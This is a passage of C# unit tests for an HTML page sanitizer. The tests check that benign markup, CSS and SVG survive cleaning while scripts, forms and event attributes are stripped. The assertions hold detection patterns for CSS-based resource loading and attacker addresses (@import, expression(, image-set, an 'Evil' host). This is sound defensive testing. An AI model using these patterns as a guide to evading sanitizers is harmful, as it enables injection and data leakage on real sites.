            <p>One<p>Two <strong>bold</strong> <a href="tel:+4512345678">Ring</a> <a href="mailto:a@b.dk">Skriv</a>
            <a href="https://example.org/map?a=1&amp;b=2" target="_blank" rel="me">Kort</a></p>
            <picture><source srcset="images/cow.jpg 800w" media="(min-width: 800px)" sizes="50vw"><img src="./images/cow.jpg" alt="A &quot;red&quot; cow" width="800" height="600" loading="lazy"></picture>
            <img src="images/red%20barn.jpg" alt="Barn" style="float: right; background: url(images/cow.jpg)">
            <svg viewBox="0 0 100 50" role="img" aria-labelledby="t" xmlns="http://www.w3.org/2000/svg">
              <title id="t">Sign</title>
              <defs><clipPath id="torn"><path d="M0 0L100-5 98 48.5.5 50z"/></clipPath>
              <linearGradient id="g" gradientUnits="userSpaceOnUse"><stop offset="0" stop-color="#fff"/></linearGradient>
              <filter id="rough"><feTurbulence type="fractalNoise" baseFrequency=".04" numOctaves="2"/><feDisplacementMap in="SourceGraphic" scale="4"/></filter></defs>
              <g filter="url(#rough)" transform="rotate(-2 50 25) scale(1.1,1)"><rect width="100" height="50" fill="url(#g)"/><use xlink:href="#torn"/>
              <image href="images/cow.jpg" width="40" height="30" clip-path="url(#torn)"/><text x="5" y="5" font-family="'Hand', serif">Open</text></g>
            </svg>
            <details open><summary>Prices</summary><table><tr><th scope="col">Milk<td colspan="2">9</table></details>
            </main></body></html>
            """;
        var result = FreePageCleaner.Clean(html, PageFiles, Domain);
        Assert.That(result.Dropped, Is.Empty);
        var page = result.Html!;
        AssertOnlyWhatIsAllowed(page);

        foreach (var kept in new[]
                 {
                     "<!DOCTYPE html>\n<html lang=\"da\" class=\"no-js\">", "<title>Green &amp; Meadow</title>", "<body class=\"farm\">",
                     "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">",
                     "--paper: #f6f1e4;", "rgb(40 30 20 / 90%)", $"--photo: url(\"{Cow}\")", $"src: url(\"{Font}\") format(\"woff2\"), local(\"Comic Sans MS\")",
                     "font: 1rem/1.5 \"Hand\", serif;", "url(\"data:image/png;base64,iVBORw0KGgo=\") repeat", "h1::before", "content: \"\u201c\"",
                     $"url(\"{Cow}\") center / cover no-repeat", "clip-path: url(\"#torn\")", "drop-shadow(0 2px 4px rgba(0,0,0,.3))", "calc(100% - 2 * var(--gap, 1em))",
                     @".md\3a row > a:not([href^=""http""]):hover, li:nth-child(2n + 1)", "translate(-50%, -.5em) rotate(3deg) !important",
                     $"image-set(url(\"{Cow}\") 1x, url(\"{Cow}\") 2x)", "@media (min-width: 40em) and (400px <= width < 900px)", "repeat(auto-fit, minmax(12rem, 1fr))",
                     "@supports (display: grid)", "& .b { color: blue }", "&:hover { color: green }", "50% { rotate: 1deg }",
                     "<a href=\"#prices\">", "<a href=\"/posts\" hreflang=\"da\">", "Køer … © 2026", "<p>One</p><p>Two <strong>bold</strong>",
                     "<a href=\"tel:+4512345678\">", "<a href=\"mailto:a@b.dk\">",
                     "<a href=\"https://example.org/map?a=1&amp;b=2\" target=\"_blank\" rel=\"me noopener noreferrer\">",
                     $"<source srcset=\"{Cow} 800w\" media=\"(min-width: 800px)\" sizes=\"50vw\">",
                     $"<img src=\"{Cow}\" alt=\"A &quot;red&quot; cow\" width=\"800\" height=\"600\" loading=\"lazy\">",
                     $"<img src=\"{Spaced}\" alt=\"Barn\" style=\"float: right; background: url(&quot;{Cow}&quot;)\">",
                     "<svg viewBox=\"0 0 100 50\" role=\"img\" aria-labelledby=\"t\">", "<title id=\"t\">Sign</title>",
                     "<path d=\"M0 0L100-5 98 48.5.5 50z\">", "gradientUnits=\"userSpaceOnUse\"", "baseFrequency=\".04\"",
                     "filter=\"url(&quot;#rough&quot;)\" transform=\"rotate(-2 50 25) scale(1.1,1)\"", "<use xlink:href=\"#torn\">",
                     $"<image href=\"{Cow}\" width=\"40\" height=\"30\" clip-path=\"url(&quot;#torn&quot;)\">", "font-family=\"'Hand', serif\"",
                     "<details open=\"\"><summary>Prices</summary>", "<th scope=\"col\">Milk</th><td colspan=\"2\">9</td>"
                 })
        {
            Assert.That(page, Does.Contain(kept));
        }

        // what is clean stays as it is
        Assert.That(FreePageCleaner.Clean(page.Replace(Cow, "images/cow.jpg").Replace(Font, "fonts/hand.woff2")
            .Replace(Spaced, "images/red barn.jpg"), PageFiles, Domain).Html, Is.EqualTo(page));
    }

    /// <summary>A browser ends an open paragraph at the next block; were it written as ending after it, an empty one would follow</summary>
    [Test]
    public void AParagraphLeftOpenEndsWhereABrowserEndsIt()
    {
        foreach (var block in "address article aside blockquote details div dl figure footer h2 header hr main menu nav ol p section table ul".Split(' '))
        {
            var end = block == "hr" ? "" : $"</{block}>";
            Assert.That(Clean($"<div><p>One<{block}>{end}two</div>"), Does.Contain($"<div><p>One</p><{block}>{end}two</div>"));
        }
    }

    [Test]
    public void AHeadingClosedWithAnotherHeadingsTagEndsThere()
    {
        Assert.That(Clean("<h1>Our farm</h2><p>Milk</p>"), Does.Contain("<h1>Our farm</h1><p>Milk</p>"));
        Assert.That(Clean("<h2>Milk<h3>Eggs</h2><p>x</p>"), Does.Contain("<h2>Milk<h3>Eggs</h3><p>x</p></h2>").Or.Contain("<h2>Milk</h2><h3>Eggs</h3><p>x</p>"));
    }

    /// <summary>In an svg a tag may close itself, also one that would hold the rest of the page elsewhere</summary>
    [TestCase("title", "<title></title>")]
    [TestCase("style", "")]
    [TestCase("script", "")]
    public void ATagThatClosesItselfInAnSvgHoldsNothing(string name, string kept)
    {
        var page = Clean($"<svg><{name}/><rect width='9'/></svg><p>Milk</p>");
        Assert.That(page, Does.Contain($"<svg>{kept}<rect width=\"9\"></rect></svg><p>Milk</p>"));
    }

    [Test]
    public void TextStaysAsItReads()
    {
        Assert.That(Clean("\ufeff<style>p{}</style><p>x"), Does.Contain("<body><p>x</p></body>"));
        Assert.That(Clean("<pre>\n\n  a\n</pre><pre>b</pre>"), Does.Contain("<pre>\n\n  a\n</pre><pre>\nb</pre>"));
        Assert.That(Clean("<p title='&check; &amp;lt; \"'>&check; &amp;lt;b> &#x41 AT&T</p>"), Does.Contain("<p title=\"✓ &amp;lt; &quot;\">✓ &amp;lt;b&gt; A AT&amp;T</p>"));
        Assert.That(Clean("<svg><text>a<![CDATA[<b>]]></text><style><![CDATA[.a>b{}]]></style></svg>"), Does.Contain("<text>a&lt;b&gt;</text>").And.Contain("<style>.a>b{}</style>"));
        Assert.That(Clean("<noscript><p>No script</p><style>p{}</style></noscript>"), Does.Contain("<p>No script</p>").And.Contain("<style>p{}</style>"));
    }

    /// <summary>Tags left open are opened again in each paragraph, so a small document can be a very big page</summary>
    [Test]
    public void ADocumentThatWouldFillTheMemoryIsRefused()
    {
        var open = string.Concat(Enumerable.Range(0, 300).Select(i => $"<b class={i}>"));
        var html = "<p>" + open + string.Concat(Enumerable.Repeat("<p>x", 120_000));
        var before = GC.GetAllocatedBytesForCurrentThread();
        var result = FreePageCleaner.Clean(html, PageFiles, Domain);
        Assert.That(result.Html, Is.Null);
        Assert.That(result.Problem, Does.Contain("left open"));
        Assert.That(GC.GetAllocatedBytesForCurrentThread() - before, Is.LessThan(300L * 1024 * 1024));
    }

    [Test]
    public void TheHeadKeepsWhatThePageSaysOfItself()
    {
        var page = Clean("""
            <head><title>Mine</title><link rel="canonical" href="https://www.example.org/farm">
            <meta name="description" content="Milk &amp; eggs"><meta name="Robots" content="noindex"><meta name="theme-color" content="#fff" media="(prefers-color-scheme: light)">
            <meta property="og:title" content="Farm"><meta property="og:image" content="images/cow.jpg"><meta property="og:url" content="https://www.example.org/farm"></head>
            """);
        Assert.That(page, Does.Contain("<title>Mine</title>"));
        Assert.That(page, Does.Contain("<link rel=\"canonical\" href=\"https://www.example.org/farm\">"));
        Assert.That(page, Does.Contain("<meta name=\"description\" content=\"Milk &amp; eggs\">"));
        Assert.That(page, Does.Contain("<meta name=\"robots\" content=\"noindex\">"));
        Assert.That(page, Does.Contain("<meta name=\"theme-color\" content=\"#fff\" media=\"(prefers-color-scheme: light)\">"));
        Assert.That(page, Does.Contain("<meta property=\"og:title\" content=\"Farm\">"));
        Assert.That(page, Does.Contain($"<meta property=\"og:image\" content=\"https://{Domain}{Cow}\">"));
        Assert.That(page, Does.Contain("<meta property=\"og:url\" content=\"https://www.example.org/farm\">"));
        Assert.That(Regex.Count(page, "<title>"), Is.EqualTo(1));
        Assert.That(Regex.Count(page, "canonical"), Is.EqualTo(1));
    }

    [TestCase("<a href=/x target=_BLANK>", "<a href=\"/x\" target=\"_blank\" rel=\"noopener noreferrer\">")]
    [TestCase("<a href=/x target=_blank target=x rel='opener noopener me'>", "<a href=\"/x\" target=\"_blank\" rel=\"opener noopener me noreferrer\">")]
    [TestCase("<a href=/x target=elsewhere rel=nofollow>", "<a href=\"/x\" rel=\"nofollow\">")]
    [TestCase("<svg><a href=/x target=_blank>", "<a href=\"/x\" target=\"_blank\" rel=\"noopener noreferrer\">")]
    public void ATabThatALinkOpensDoesNotKnowThePage(string link, string cleaned) =>
        Assert.That(Clean($"{link}x</a>"), Does.Contain(cleaned));

    [TestCase("<p>x</p>")]
    [TestCase("<title> </title><link rel=canonical href=''><p>x</p>")]
    [TestCase("")]
    public void APageWithoutATitleOrCanonicalLinkGetsThem(string html)
    {
        var page = Clean(html);
        Assert.That(page, Does.Contain($"<title>{Domain}</title>"));
        Assert.That(page, Does.Contain($"<link rel=\"canonical\" href=\"https://{Domain}/\">"));
        Assert.That(page, Does.Not.Contain("robots"));
    }

    [TestCase("images/cow.jpg?v=2")]
    [TestCase("./images/cow.jpg?")]
    [TestCase("images/cow.jpg?a#b")]
    [TestCase("images/%63ow.jpg#b?a")]
    public void AFileIsFoundByItsNameWhateverFollows(string name)
    {
        var page = Clean($"<style>p{{background:url({name})}}</style><img src='{name}' srcset='{name} 2x'><svg><image href='{name}'/></svg>");
        Assert.That(Regex.Count(page, $"\"{Cow}[ \"]"), Is.EqualTo(4), page);
    }

    [Test]
    public void ALinkToAFileOfThePageGetsItsAddress()
    {
        Assert.That(Clean("<a href='images/cow.jpg'>Cow</a>"), Does.Contain($"<a href=\"{Cow}\">Cow</a>"));
        Assert.That(Clean("<a href='images/pig.jpg'>Pig</a><a href='#cow'>x</a>"), Does.Contain("<a href=\"images/pig.jpg\">Pig</a><a href=\"#cow\">x</a>"));
    }

    [TestCase("<b>Fresh</b> <i>milk</i>")]
    [TestCase("<title>x</title>\n<style>p{}</style>\n <b>Fresh</b> <i>milk</i>")]
    [TestCase("<html><head> </head>\n<b>Fresh</b> <i>milk</i></html>")]
    [TestCase("<html>\n<head> </head>\n<body><b>Fresh</b> <i>milk</i></body>\n</html>\n")]
    public void ABlankBetweenWordsIsKept(string html) =>
        Assert.That(Clean(html), Does.Contain("<body><b>Fresh</b> <i>milk</i>"));

    [Test]
    public void DataAttributesAreKept()
    {
        Assert.That(Clean("<style>p::before{content:attr(data-price)}</style><p data-price='9 kr.' data-a.b=x data=x>Milk"),
            Does.Contain("<p data-price=\"9 kr.\">Milk"));
    }

    [Test]
    public void AnSvgSwitchIsKept()
    {
        Assert.That(Clean("<svg><switch><foreignObject><p>x</p></foreignObject><g><text systemLanguage='da'>Hej</text></g></switch></svg>"),
            Does.Contain("<svg><switch><g><text systemLanguage=\"da\">Hej</text></g></switch></svg>"));
    }

    [Test]
    public void ATagThatIsNotKeptLeavesItsText()
    {
        var result = FreePageCleaner.Clean(
            "<form><label>Name <input></label><button>Send</button></form><center>Hi</center><script>one()</script><script>two()</script>",
            PageFiles, Domain);
        Assert.That(result.Html, Does.Contain("<body>Name SendHi</body>"));
        Assert.That(result.Dropped, Is.EquivalentTo(new[] { "<form>", "<label>", "<input>", "<button>", "<center>", "<script> x2" }));
    }

    [Test]
    public void WhatWasDroppedStaysAShortList()
    {
        var html = new StringBuilder();
        for (var i = 0; i < 5000; i++)
        {
            html.Append("<x").Append(i).Append("><img src=\"").Append('a', 60).Append(i).Append("\nfake log line\">");
            html.Append("</x").Append(i).Append('>');
        }

        var dropped = FreePageCleaner.Clean(html.ToString(), PageFiles, Domain).Dropped;
        Assert.That(dropped, Has.Count.LessThanOrEqualTo(40));
        Assert.That(dropped, Has.All.Length.LessThan(100));
        Assert.That(string.Concat(dropped), Does.Not.Contain("\n"));
    }

    //
    // The check
    //

    private static string Clean(string html)
    {
        var result = FreePageCleaner.Clean(html, PageFiles, Domain);
        Assert.That(result.Html, Is.Not.Null, result.Problem);
        return result.Html!;
    }

    /// <summary>Read once more the page says the same: nothing in it was waiting to be read as something else</summary>
    private static void AssertCleansToItself(string page) =>
        Assert.That(Clean(page.Replace(Cow, "images/cow.jpg").Replace(Font, "fonts/hand.woff2")), Is.EqualTo(page));

    private static void AssertOnlyWhatIsAllowed(string page)
    {
        // read as a browser reads it, which runs no script on the page
        var document = new HtmlParser(new HtmlParserOptions { IsScripting = false }).ParseDocument(page);
        foreach (var element in document.All)
        {
            Assert.That(AllowedElements, Does.Contain(element.LocalName.ToLowerInvariant()), page);
            foreach (var attribute in element.Attributes)
            {
                AssertAttribute(element.LocalName, attribute.Name, attribute.Value, page);
            }

            if (element.LocalName == "style")
            {
                // in the head a browser reads it as CSS up to a tag, and there is nothing to read one from
                Assert.That(element.ParentElement!.LocalName, Is.EqualTo("head"), page);
                Assert.That(Regex.IsMatch(element.TextContent, "<[^ =]"), Is.False, page);
                AssertCss(element.TextContent, page);
            }
        }

        Assert.That(document.Descendants<IComment>(), Is.Empty, page);

        // The writer leaves no other <: the page is the tags it wrote and nothing a browser could make one of
        Assert.That(Regex.IsMatch(page, "<(?![a-z/! =])", RegexOptions.IgnoreCase), Is.False, page);
    }

    private static void AssertAttribute(string element, string name, string value, string page)
    {
        Assert.That(Regex.IsMatch(name, "^[a-z][a-zA-Z0-9:-]*$"), Is.True, $"{name}: {page}");
        Assert.That(name, Does.Not.StartWith("on"), page);
        Assert.That(BarredAttributes, Does.Not.Contain(name.ToLowerInvariant()), page);
        if (!AddressAttributes.Contains(name))
        {
            // shown or read, never fetched; but the look of a shape can hold a url()
            AssertCss(name is "title" or "alt" or "content" or "class" or "id" ? "" : value, page);
            return;
        }

        switch (name)
        {
            case "style":
                AssertCss(value, page);
                break;
            case "src":
                Assert.That(value, Does.StartWith(Files), page);
                break;
            case "srcset":
                Assert.That(value.Split(", "), Has.All.StartsWith(Files), page);
                break;
            case "href" or "xlink:href" when element is "a" or "link":
                Assert.That(Regex.IsMatch(value, @"^(https?:|mailto:|tel:|(?![a-z][a-z0-9+.-]*:))[^\x00-\x1f]*\z", RegexOptions.IgnoreCase), Is.True, $"{value}: {page}");
                break;
            case "href" or "xlink:href" when element is "image" or "feImage":
                Assert.That(value, Does.StartWith(Files), page);
                break;
            default:
                Assert.That(value, Does.StartWith("#"), page);
                break;
        }
    }

    private static void AssertCss(string css, string page)
    {
        // The addresses and the strings, from the start, as they follow each other: a quote in either is escaped
        foreach (Match part in Regex.Matches(css, "url\\(\"(?<address>[^\"]*)\"\\)|\"[^\"]*\"|(?<open>url\\(|\")", RegexOptions.IgnoreCase))
        {
            Assert.That(part.Groups["open"].Success, Is.False, $"an address or string that doesn't end: {page}");
            if (part.Groups["address"].Success)
            {
                var address = Regex.Replace(part.Groups["address"].Value, @"\\([0-9a-fA-F]{1,6}) ?", m => ((char)int.Parse(m.Groups[1].Value, NumberStyles.HexNumber)).ToString());
                Assert.That(Regex.IsMatch(address, $"^({Files}|#|data:image/|data:font/)"), Is.True, $"{address}: {page}");
                Assert.That(address.LastIndexOf('#'), Is.LessThanOrEqualTo(0), $"a fragment in {address}: {page}");
            }
        }

        // What is left has no function that loads something, and none of the attacks' addresses in any
        var rest = Regex.Replace(Regex.Replace(css, "(url|type)\\(\"[^\"]*\"\\)", "", RegexOptions.IgnoreCase), "\"[^\"]*\"", "\"");
        rest = Regex.Replace(rest, @"\\([0-9a-fA-F]{1,6}) ?", m => ((char)int.Parse(m.Groups[1].Value, NumberStyles.HexNumber)).ToString());
        Assert.That(Regex.IsMatch(rest, @"image-set\(([^()""]|\([^()""]*\))*(""|var\(|attr\(|env\()", RegexOptions.IgnoreCase), Is.False, page);
        Assert.That(Regex.IsMatch(rest, @"@import|@namespace|@document|\b(src|image|element|paint|expression|filter-image)\(", RegexOptions.IgnoreCase), Is.False, page);
        Assert.That(Regex.IsMatch(rest, $@"[\w-]\([^()]*{Evil}"), Is.False, page);
    }

    private static HashSet<string> Words(string words) => words.Split(' ', StringSplitOptions.RemoveEmptyEntries).ToHashSet();
}
